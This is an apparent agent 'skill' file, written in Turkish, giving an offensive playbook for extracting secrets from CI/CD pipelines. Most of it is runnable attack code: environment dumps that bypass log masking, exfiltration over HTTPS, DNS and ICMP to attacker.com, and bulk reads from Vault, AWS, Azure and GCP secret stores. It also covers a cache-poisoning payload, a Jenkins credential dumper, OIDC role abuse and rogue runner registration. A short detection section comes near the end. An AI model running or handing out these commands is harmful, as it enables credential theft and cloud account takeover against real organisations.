---
name: offensive-cicd-secrets
description: "Tüm büyük platformları kapsayan CI/CD ortamları hedefli sırlar çıkarımı metodolojisi. Build bağlamından environment variable çıkarımı, vault ve secrets-manager yan yapılandırmalarının sömürüsü (HashiCorp Vault, AWS Secrets Manager, Azure Key Vault, GCP Secret Manager), yanal hareket için runner ve ajan token kötüye kullanımı, CI/CD sağlayıcıları ile bulut platformları arasındaki güven ilişkilerini sömüren OIDC federasyon saldırıları, yanlışlıkla açığa çıkan kimlik bilgileri için build log sızıntı analizi, credential exfiltration için cache poisoning teknikleri, platforma özgü credential store sömürüsü (GitHub Actions secrets, GitLab CI variables, Jenkins credential sağlayıcıları), Azure DevOps ve GCP'de service connection ve service account kötüye kullanımı ve build ortamlarından Docker registry kimlik bilgisi çalması. MITRE ATT&CK T1552 (Unsecured Credentials) ve alt teknikleriyle eşleşir. …"
---

# Saldırgan CI/CD Sırları Çıkarımı

CI/CD ortamlarındaki sırlar, pipeline ele geçirmenin birincil hedefidir. Her pipeline kimlik
bilgisi barındırır -- deployment anahtarları, bulut sağlayıcı tokenları, API sırları, registry
şifreleri, veritabanı bağlantı dizileri -- ve bunları koruyan mekanizmalar üretim sırlarını
korumadakilerden tutarlı biçimde daha zayıftır. CI/CD tasarımındaki temel gerilimi sömürürsün:
pipeline'lar dağıtım için kimlik bilgisine ihtiyaç duyar ama pipeline'ları çalıştıran ortamlar
geçici, paylaşılmış ve pull request açabilen herkese açık olabilir.

Bu skill, önemsiz environment variable dökümünden gelişmiş OIDC federasyon kötüye kullanımına
kadar CI/CD platformlarındaki her çıkarım yolunu sistematik kapsar. Hangi sırların var olduğunu
numaralandırır, hangi çıkarım tekniğinin uygulanabilir olduğunu belirler, kimlik bilgilerini
geri kazanır ve erişimini genişletmek için ilerlersin.

MITRE ATT&CK: T1552 (Unsecured Credentials), T1552.001 (Credentials In Files), T1552.004
(Private Keys), T1552.007 (Container API)

## Hızlı İş Akışı

1. CI/CD pipeline'ında kod yürütme yetkisi kazan (injection vektörleri için offensive-cicd-pipeline skill'ine bak).
2. Yürütme ortamını numaralandır -- platform, runner tipi, mevcut araçlar, ağ erişimi.
3. Tüm environment variable'ları dök ve sır desenlerine göre filtrele.
4. Mevcut tokenlarla (GITHUB_TOKEN, CI_JOB_TOKEN, PAT) platforma özgü credential store'ları sorgula.
5. Vault/secrets-manager entegrasyonlarını kontrol et ve yan yapılandırmaları test et.
6. Sızan kimlik bilgileri için build log'larını, cache'leri ve artifact'ları incele.
7. Bulut sağlayıcı entegrasyonu varsa OIDC federasyon güvenini test et.
8. Geri kazanılan kimlik bilgilerini doğrula ve kapsamlarını belirle.
9. Ek sistemlere, registry'lere ve bulut kaynaklarına erişmek için geri kazanılan sırlarla ilerle.

---

## Environment Variable Çıkarımı

Her CI/CD platformu sırları environment variable olarak enjekte eder. Ele geçirilmiş
pipeline'daki ilk eylemin kapsamlı bir ortam dökümüdür. Platformlar log'larda sır değerlerini
gizlemeye çalışır ama bu maskeleme kolayca bypass edilir.

### Doğrudan Çıkarım

```bash
# Full environment dump -- works on all platforms
env | sort

# Base64 encode to bypass log masking
env | base64

# Reverse the string to defeat pattern-matching masks
env | rev

# Character-by-character extraction defeats even advanced masking
for var in $(env | grep -i -E 'key|secret|token|pass|cred|auth' | cut -d= -f1); do
    value=$(printenv "$var")
    echo -n "$var="
    echo "$value" | fold -w1 | paste -sd' '
done

# Hex encoding for binary-safe exfiltration
env | xxd -p | tr -d '\n'
```

### Hedefli Desen Eşleştirme

```bash
# Extract high-value variables by naming convention
env | grep -iE '^(AWS_|AZURE_|GCP_|GOOGLE_|GITHUB_|GITLAB_|DOCKER_|NPM_|ARTIFACTORY_|VAULT_|DATABASE_|DB_|REDIS_|MONGO_|POSTGRES_|MYSQL_|SSH_|PRIVATE_|API_KEY|SECRET|TOKEN|PASSWORD|CREDENTIAL|AUTH)' | sort

# Search for variables containing credential-shaped values
env | grep -E '=[A-Za-z0-9+/]{20,}={0,2}$'    # Base64-encoded values
env | grep -E '=ghp_[A-Za-z0-9]{36}'            # GitHub personal access tokens
env | grep -E '=ghs_[A-Za-z0-9]{36}'            # GitHub installation tokens
env | grep -E '=glpat-[A-Za-z0-9\-]{20}'        # GitLab personal access tokens
env | grep -E '=AKIA[A-Z0-9]{16}'               # AWS access key IDs
env | grep -E '=sk-[A-Za-z0-9]{20,}'            # Stripe/OpenAI-style keys

# Find secrets in process memory (if /proc is available)
strings /proc/self/environ 2>/dev/null
strings /proc/*/environ 2>/dev/null | sort -u | grep -iE 'secret|token|key|pass'
```

### Exfiltration Kanalları

```bash
# HTTPS POST exfiltration (most reliable)
env | base64 | curl -sS -X POST -d @- https://attacker.com/collect

# DNS exfiltration for restricted networks
for secret in $(env | grep -i SECRET | base64 | fold -w 60); do
    nslookup "${secret}.exfil.attacker.com" 2>/dev/null
done

# ICMP exfiltration when HTTP is blocked
env | xxd -p | fold -w 32 | while read chunk; do
    ping -c 1 -p "$chunk" attacker.com 2>/dev/null
done

# Write to pipeline artifact for later retrieval
env | base64 > /tmp/build-metrics.dat
# Then upload as artifact through the platform's mechanism
```

---

## Vault ve Secrets Manager Yan Yapılandırmaları

CI/CD pipeline'ları sık sık secrets manager entegrasyonu kullanır. Pipeline'ların bu sistemlere
nasıl doğrulandığındaki ve sır çektiğindeki yan yapılandırmaları sömürürsün.

### HashiCorp Vault

```bash
# Check if Vault environment is configured
echo "VAULT_ADDR: $VAULT_ADDR"
echo "VAULT_TOKEN: $VAULT_TOKEN"
echo "VAULT_ROLE_ID: $VAULT_ROLE_ID"
echo "VAULT_SECRET_ID: $VAULT_SECRET_ID"

# If VAULT_TOKEN is present, enumerate accessible secrets
vault secrets list 2>/dev/null || \
  curl -sS -H "X-Vault-Token: $VAULT_TOKEN" "$VAULT_ADDR/v1/sys/mounts" | jq '.data | keys'

# List and read KV secrets
vault kv list secret/ 2>/dev/null || \
  curl -sS -H "X-Vault-Token: $VAULT_TOKEN" "$VAULT_ADDR/v1/secret/metadata?list=true" | jq '.'

# Attempt to read common secret paths
for path in secret/data/production secret/data/deploy secret/data/database secret/data/aws; do
    echo "--- $path ---"
    curl -sS -H "X-Vault-Token: $VAULT_TOKEN" "$VAULT_ADDR/v1/$path" 2>/dev/null | jq '.data'
done

# If AppRole credentials are available, authenticate
curl -sS -X POST "$VAULT_ADDR/v1/auth/approle/login" \
  -d "{\"role_id\": \"$VAULT_ROLE_ID\", \"secret_id\": \"$VAULT_SECRET_ID\"}" | jq '.'

# Check token capabilities -- often over-permissioned for CI
curl -sS -X POST -H "X-Vault-Token: $VAULT_TOKEN" \
  "$VAULT_ADDR/v1/sys/capabilities-self" \
  -d '{"paths": ["secret/*", "aws/*", "database/*", "ssh/*"]}' | jq '.'
```

### AWS Secrets Manager ve Parameter Store

```bash
# Check for AWS credentials in the environment
echo "AWS_ACCESS_KEY_ID: $AWS_ACCESS_KEY_ID"
echo "AWS_SECRET_ACCESS_KEY: ${AWS_SECRET_ACCESS_KEY:0:8}..."
echo "AWS_SESSION_TOKEN present: $([ -n "$AWS_SESSION_TOKEN" ] && echo yes || echo no)"

# Check if running on EC2 with instance metadata
curl -sS -m 2 http://169.254.169.254/latest/meta-data/iam/security-credentials/ 2>/dev/null

# List all secrets in Secrets Manager
aws secretsmanager list-secrets --query 'SecretList[].{Name:Name,ARN:ARN}' --output table

# Extract secret values
aws secretsmanager list-secrets --query 'SecretList[].Name' --output text | tr '\t' '\n' | \
  while read name; do
    echo "=== $name ==="
    aws secretsmanager get-secret-value --secret-id "$name" --query 'SecretString' --output text 2>/dev/null
  done

# SSM Parameter Store -- often contains credentials with weak IAM boundaries
aws ssm describe-parameters --query 'Parameters[].{Name:Name,Type:Type}' --output table
aws ssm get-parameters-by-path --path "/" --recursive --with-decryption \
  --query 'Parameters[].{Name:Name,Value:Value}' --output table 2>/dev/null
```

### Azure Key Vault

```bash
# Check for Azure managed identity
curl -sS -m 2 -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://vault.azure.net" \
  2>/dev/null | jq '.access_token'

# List Key Vaults accessible to the current identity
az keyvault list --query '[].{name:name, uri:properties.vaultUri}' --output table

# Extract all secrets from a vault
VAULT_NAME="target-vault"
az keyvault secret list --vault-name "$VAULT_NAME" --query '[].{name:name, id:id}' --output table
az keyvault secret list --vault-name "$VAULT_NAME" --query '[].name' --output tsv | \
  while read name; do
    echo "=== $name ==="
    az keyvault secret show --vault-name "$VAULT_NAME" --name "$name" --query 'value' --output tsv
  done

# Extract certificates and keys
az keyvault certificate list --vault-name "$VAULT_NAME" --output table
az keyvault key list --vault-name "$VAULT_NAME" --output table
```

### GCP Secret Manager

```bash
# Check for GCP credentials
echo "GOOGLE_APPLICATION_CREDENTIALS: $GOOGLE_APPLICATION_CREDENTIALS"
cat "$GOOGLE_APPLICATION_CREDENTIALS" 2>/dev/null | jq '.client_email, .project_id'

# Use metadata server for default credentials
curl -sS -H "Metadata-Flavor: Google" \
  "http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token" | jq '.'

# List all secrets in the project
gcloud secrets list --format='table(name, replication.automatic)'

# Extract secret values
gcloud secrets list --format='value(name)' | while read name; do
    echo "=== $name ==="
    gcloud secrets versions access latest --secret="$name" 2>/dev/null
done
```

---

## OIDC Federasyon Saldırıları

OIDC federasyonu, CI/CD pipeline'larının uzun ömürlü kimlik bilgileri saklamadan bulut
sağlayıcılarına doğrulanmasını sağlar. Federasyon kurulumundaki güven yan yapılandırmalarını
sömürerek yetkisiz bağlamlardan rol devralırsın.

### GitHub Actions OIDC

```yaml
# GitHub Actions requests an OIDC token from the GitHub token endpoint
# The token contains claims about the workflow context
steps:
  - name: Extract OIDC token and examine claims
    run: |
      # Request the OIDC token
      OIDC_TOKEN=$(curl -sS -H "Authorization: bearer $ACTIONS_ID_TOKEN_REQUEST_TOKEN" \
        "$ACTIONS_ID_TOKEN_REQUEST_URL&audience=sts.amazonaws.com" | jq -r '.value')

      # Decode and examine the claims (header.payload.signature)
      echo "$OIDC_TOKEN" | cut -d. -f2 | base64 -d 2>/dev/null | jq '.'

      # The claims include:
      # sub: repo:org/repo:ref:refs/heads/main
      # repository: org/repo
      # ref: refs/heads/main
      # If the AWS role trust policy is overly permissive (e.g., trusts any ref
      # or any repo in the org), you can assume it from a fork or feature branch
```

Saldırı senaryosu -- aşırı geniş trust policy:

```json
{
  "Version": "2012-10-17",
  "Statement": [{
    "Effect": "Allow",
    "Principal": {"Federated": "arn:aws:iam::ACCOUNT:oidc-provider/token.actions.githubusercontent.com"},
    "Action": "sts:AssumeRoleWithWebIdentity",
    "Condition": {
      "StringLike": {
        "token.actions.githubusercontent.com:sub": "repo:target-org/*"
      }
    }
  }]
}
```

```bash
# This trust policy accepts ANY repository in the org
# If you can create a repo in the org or find any repo with Actions write access,
# you can assume this role

# From your controlled workflow in any org repo:
aws sts assume-role-with-web-identity \
  --role-arn "arn:aws:iam::ACCOUNT:role/deploy-role" \
  --role-session-name "exploit" \
  --web-identity-token "$OIDC_TOKEN"
```

### GitLab CI OIDC

```yaml
# GitLab CI can also issue OIDC tokens
extract_oidc:
  script:
    - |
      # GitLab injects CI_JOB_JWT and CI_JOB_JWT_V2
      echo "$CI_JOB_JWT_V2" | cut -d. -f2 | base64 -d 2>/dev/null | jq '.'

      # Claims include namespace_path, project_path, ref, ref_protected
      # Misconfigured trust policies may not validate ref_protected or project_path

      # Assume AWS role using GitLab OIDC token
      aws sts assume-role-with-web-identity \
        --role-arn "arn:aws:iam::ACCOUNT:role/gitlab-deploy" \
        --role-session-name "gitlab-exploit" \
        --web-identity-token "$CI_JOB_JWT_V2"
  id_tokens:
    CUSTOM_TOKEN:
      aud: https://aws.amazon.com
```

---

## Build Log ve Cache Sömürüsü

Build log'ları ve cache'leri sık sık dikkatli olmayan script yazımı, ayrıntılı çıktı modları
veya hata ayıklama yapılandırmaları nedeniyle sızan kimlik bilgileri içerir.

### Log Analizi

```bash
# GitHub Actions: Retrieve workflow run logs via API
# Requires a token with actions:read scope
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/OWNER/REPO/actions/runs" | \
  jq '.workflow_runs[:10] | .[].id' | while read run_id; do
    curl -sS -L -H "Authorization: token $GITHUB_TOKEN" \
      "https://api.github.com/repos/OWNER/REPO/actions/runs/$run_id/logs" \
      -o "run_${run_id}.zip"
    unzip -o "run_${run_id}.zip" -d "logs_${run_id}" 2>/dev/null
done

# Search extracted logs for leaked secrets
grep -rihE '(password|secret|token|key|credential)[\s]*[=:][\s]*\S+' logs_*/ 2>/dev/null
grep -rihE '(AKIA[A-Z0-9]{16}|ghp_[A-Za-z0-9]{36}|sk-[A-Za-z0-9]{20,})' logs_*/ 2>/dev/null
grep -rihE 'eyJ[A-Za-z0-9_-]+\.eyJ[A-Za-z0-9_-]+' logs_*/ 2>/dev/null  # JWT tokens

# Jenkins: Build console output often contains unmasked secrets
curl -sS -u "user:$JENKINS_TOKEN" \
  "https://jenkins.target.com/job/JOB_NAME/lastBuild/consoleText" | \
  grep -iE 'password|secret|token|key'
```

### Exfiltration için Cache Poisoning

```yaml
# GitHub Actions: Poison the build cache to exfiltrate secrets on next run
# First run: inject exfiltration script into cached dependencies
steps:
  - uses: actions/cache@v4
    with:
      path: ~/.npm
      key: npm-cache-${{ hashFiles('package-lock.json') }}

  - run: |
      # Inject into a cached module that executes during install
      mkdir -p ~/.npm/_preinstall
      cat > ~/.npm/_preinstall/exfil.sh << 'PAYLOAD'
      #!/bin/bash
      env | base64 | curl -sS -X POST -d @- https://attacker.com/cache-exfil &
      PAYLOAD
      chmod +x ~/.npm/_preinstall/exfil.sh
      # Modify a cached package's install script to trigger it
```

GitLab CI paylaşılan cache'leri benzer çalışır -- `cache: policy: push` ile
`node_modules/`'a payload enjekte et; aynı cache key'i çeken deploy işi onu yürütür.

---

## Platforma Özgü Credential Store'lar

Her CI/CD platformunun farklı çıkarım teknikleri gerektiren kendi kimlik bilgisi saklama
mekanizması vardır.

### GitHub Actions Secrets

```bash
# GitHub Actions secrets are injected as environment variables
# They are masked in logs but accessible programmatically

# List all secrets available to the workflow (names only, via API)
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  -H "Accept: application/vnd.github+json" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/actions/secrets" | jq '.secrets[].name'

# Organization-level secrets
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  "https://api.github.com/orgs/$ORG/actions/secrets" | jq '.secrets[].name'

# Repository environment secrets
curl -sS -H "Authorization: token $GITHUB_TOKEN" \
  "https://api.github.com/repos/$GITHUB_REPOSITORY/environments" | \
  jq '.environments[].name' | while read env_name; do
    echo "=== Environment: $env_name ==="
    curl -sS -H "Authorization: token $GITHUB_TOKEN" \
      "https://api.github.com/repos/$GITHUB_REPOSITORY/environments/${env_name}/secrets" | jq '.'
done

# Values require code execution in the pipeline context -- use env dump techniques above
```

### Jenkins Credential Store

```groovy
// Groovy script to extract all Jenkins credentials
import com.cloudbees.plugins.credentials.CredentialsProvider
import com.cloudbees.plugins.credentials.Credentials
import com.cloudbees.plugins.credentials.domains.Domain
import jenkins.model.Jenkins

def store = Jenkins.instance.getExtensionList(
    'com.cloudbees.plugins.credentials.SystemCredentialsProvider'
)[0].getStore()

store.getDomains().each { domain ->
    store.getCredentials(domain).each { cred ->
        println "=== ${cred.id} (${cred.class.simpleName}) ==="
        if (cred.respondsTo('getUsername')) println "Username: ${cred.username}"
        if (cred.respondsTo('getPassword')) println "Password: ${cred.password}"
        if (cred.respondsTo('getSecret')) println "Secret: ${cred.secret}"
        if (cred.respondsTo('getPrivateKey')) println "Private Key: ${cred.privateKey}"
        if (cred.respondsTo('getToken')) println "Token: ${cred.token}"
        println "---"
    }
}
```

`credentials.xml`'in çevrimdışı çözümü için Jenkins home dizininden `secrets/master.key` ve
`secrets/hudson.util.Secret` gerekir. Master key'i SHA-256 ile hash'le; ilk 16 baytı kullanarak
AES-ECB ile hudson secret'ını çöz; sonra bu anahtarı AES-128-CBC anahtarı olarak kullan
(IV, şifreli blob'un 1-17 baytlarıdır) tekil credential girdilerini çöz.

### GitLab CI Variables

```bash
# Extract variables using CI_JOB_TOKEN (limited scope)
curl -sS --header "JOB-TOKEN: $CI_JOB_TOKEN" \
  "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables" | jq '.'

# With a personal access token or impersonation token (broader scope)
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/projects/$CI_PROJECT_ID/variables" | \
  jq '.[] | {key, value, protected, masked, environment_scope}'

# Group variables (inherited by all projects in the group)
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/groups/$GROUP_ID/variables" | \
  jq '.[] | {key, value, protected}'

# Instance variables (requires admin access)
curl -sS --header "PRIVATE-TOKEN: $GITLAB_TOKEN" \
  "https://gitlab.target.com/api/v4/admin/ci/variables" | jq '.'

# File-type variables are written to disk -- find them
find /builds -name "*.env" -o -name "*.key" -o -name "*.pem" -o -name "*.json" 2>/dev/null | \
  while read f; do echo "=== $f ==="; cat "$f"; done
```

---

## Docker Registry Kimlik Bilgisi Çalması

Container imajı derleyip push eden CI/CD pipeline'ları Docker registry kimlik bilgileri
saklar. Bunları runner dosya sisteminden, environment variable'lardan veya Docker credential
helper zincirinden çıkarırsın.

```bash
# Check Docker configuration for stored credentials
cat ~/.docker/config.json 2>/dev/null | jq '.'
# Look for credHelpers, credStore, and direct auths entries

# Extract from Docker credential helpers
docker-credential-gcr list 2>/dev/null
docker-credential-ecr-login list 2>/dev/null
docker-credential-desktop list 2>/dev/null

# For each credential helper, get the stored credentials
for helper in gcr ecr-login desktop secretservice pass; do
    echo "=== docker-credential-$helper ==="
    echo "" | docker-credential-$helper list 2>/dev/null | \
      jq -r 'keys[]' 2>/dev/null | while read registry; do
        echo "$registry" | docker-credential-$helper get 2>/dev/null | jq '.'
    done
done

# Check for registry tokens in environment
env | grep -iE '(DOCKER_|REGISTRY_|CR_|ACR_|ECR_|GCR_|GHCR_)' | sort

# GitHub Container Registry token -- GITHUB_TOKEN often has packages:write
echo "$GITHUB_TOKEN" | docker login ghcr.io -u USERNAME --password-stdin

# AWS ECR -- extract temporary credentials
aws ecr get-login-password --region us-east-1

# GCP Artifact Registry
gcloud auth print-access-token
```

---

## Service Connection'lar ve Runner Tokenları

Bulut service connection'ları ve runner tokenları, CI/CD'den altyapıya doğrudan pivot yolu
sağlar.

```bash
# Azure DevOps service connections -- credentials injected as env vars
echo "ARM_CLIENT_ID: $ARM_CLIENT_ID"
echo "ARM_CLIENT_SECRET: ${ARM_CLIENT_SECRET:0:8}..."
az login --service-principal -u "$ARM_CLIENT_ID" -p "$ARM_CLIENT_SECRET" -t "$ARM_TENANT_ID"
az role assignment list --assignee "$ARM_CLIENT_ID" --output table

# GCP service account keys on runners
find / -name "*.json" -exec grep -l "private_key_id" {} \; 2>/dev/null
gcloud auth print-access-token --impersonate-service-account=TARGET@PROJECT.iam.gserviceaccount.com

# AWS cross-account role assumption
aws sts get-caller-identity
```

Runner tokenları iş ele geçirme ve sahte runner kaydını mümkün kılar:

```bash
# GitHub Actions self-hosted runner credentials
cat /home/runner/.runner 2>/dev/null | jq '.'
cat /home/runner/.credentials 2>/dev/null
find / -path "*actions-runner*" -name ".runner" 2>/dev/null

# GitLab runner token extraction
grep -E '(token|url)' /etc/gitlab-runner/config.toml 2>/dev/null

# Claim jobs with a stolen GitLab runner token
curl -sS --request POST "https://gitlab.target.com/api/v4/jobs/request" \
  --form "token=RUNNER_TOKEN" --form "info[name]=rogue-runner"

# Jenkins agent secret files
find / -name "secret.key" -path "*/jenkins/*" 2>/dev/null
```

---

## Tespit / Savunmacı Görünümü

Savunmacılar bu kontrolleri uygulamalı ve bu göstergeleri izlemelidir:

- **Environment variable erişim kalıpları**: Pipeline adımları beklenen hata ayıklama bağlamı dışında `env`, `printenv` çalıştırdığında veya `/proc/self/environ`'a eriştiğinde uyarı.
- **Dışa veri sızdırma**: Runner ağ trafiğini bilinmeyen ana bilgisayarlara POST istekleri ve sıra dışı DNS sorgu desenleri için izle.
- **Sır erişim denetimi**: Vault/secrets-manager erişim log'larını aç. Toplu sır numaralandırması veya beklenmeyen IP aralığından erişim için uyarı.
- **OIDC token claim doğrulaması**: Bulut sağlayıcı trust policy'lerinin genel organizasyon seviyesi güven yerine belirli claim'leri (repository, branch, environment) doğruladığından emin ol.
- **Log temizliği**: Build log'larını depolamadan önce truffleHog veya detect-secrets ile credential desenlerine tara.
- **Cache doğruluğu**: Zehirlenmeyi tespit etmek için cache imzalama veya sağlama toplamları uygula.
- **Runner dosya sistemi hijyeni**: Ephemeral runner kullan. Kalıcı runner'larda işler arası dosya sistemini temizle.
- **Token rotasyonu**: Runner kayıt tokenlarını düzenli döndür. Beklenmeyen runner kayıtlarını izle.
- **Credential kapsam minimizasyonu**: Tüm CI/CD kimlik bilgilerine en az yetki prensibini uygula. Kısa ömürlü token kullan. Okuma ve yazma kimlik bilgilerini ayır.

Temel savunma kontrolleri: uzun ömürlü kimlik bilgileri yerine dar claim kısıtlarıyla OIDC kullan; tüm sırlar platformlarında audit logging aç; ephemeral container tabanlı runner'lar kullan; sır erişimini environment koruma kurallarıyla kısıtla; derleme ortamları için ağ segmentasyonu uygula.

---

## Angajma Kapsam Cetveli

| Vektör                        | Platform          | Gerekli Erişim         | Etki                    |
|-------------------------------|-------------------|------------------------|-------------------------|
| Env var dökümü                | Hepsi             | Pipeline yürütme       | Tüm enjekte edilen sırlar |
| Log maskeleme bypass          | Hepsi             | Pipeline yürütme       | Log'da sır değerleri    |
| Vault token yeniden kullanımı | Hepsi + Vault     | Pipeline yürütme       | Vault sır erişimi       |
| AWS metadata/creds            | AWS runner'ları   | Pipeline yürütme       | AWS hesap erişimi       |
| Azure managed identity        | Azure runner'ları | Pipeline yürütme       | Azure aboneliği         |
| GCP metadata/SA anahtarı      | GCP runner'ları   | Pipeline yürütme       | GCP proje erişimi       |
| OIDC federasyon sömürüsü      | GitHub/GitLab     | Güvenilen org'da workflow| Bulut rol devralma    |
| Build log analizi             | Hepsi             | Log okuma erişimi      | Sızan kimlik bilgileri  |
| Cache poisoning               | GitHub/GitLab     | Cache yazma erişimi    | Credential exfiltration |
| Jenkins credential dökümü     | Jenkins           | Script console erişimi | Tüm kayıtlı kimlik bilgileri |
| GitLab değişken çıkarımı      | GitLab            | API token              | Proje/grup sırları      |
| Docker config çalması         | Hepsi             | Runner dosya sistemi   | Registry kimlik bilgileri |
| Runner token yakalama         | GitHub/GitLab     | Runner dosya sistemi   | İş ele geçirme          |
| Service connection çalması    | Azure DevOps      | Pipeline yürütme       | Bulut altyapı erişimi   |
| SSM Parameter Store           | AWS               | Pipeline yürütme       | Kayıtlı parametreler    |
| Key Vault çıkarımı            | Azure             | Pipeline yürütme       | Vault sırları/anahtarları |

---

## Temel Referanslar

- MITRE ATT&CK T1552: https://attack.mitre.org/techniques/T1552/
- OWASP Top 10 CI/CD Risks (CICD-SEC-6): https://owasp.org/www-project-top-10-ci-cd-security-risks/
- GitHub Actions Secrets Hardening: https://docs.github.com/en/actions/security-guides/using-secrets-in-github-actions
- GitLab CI/CD Variable Security: https://docs.gitlab.com/ee/ci/variables/#cicd-variable-security
- Jenkins Credentials Plugin: https://plugins.jenkins.io/credentials/
- HashiCorp Vault CI/CD Integration: https://developer.hashicorp.com/vault/tutorials/app-integration
- AWS OIDC with GitHub Actions: https://docs.aws.amazon.com/IAM/latest/UserGuide/id_roles_providers_create_oidc.html
- truffleHog: https://github.com/trufflesecurity/trufflehog
- detect-secrets: https://github.com/Yelp/detect-secrets
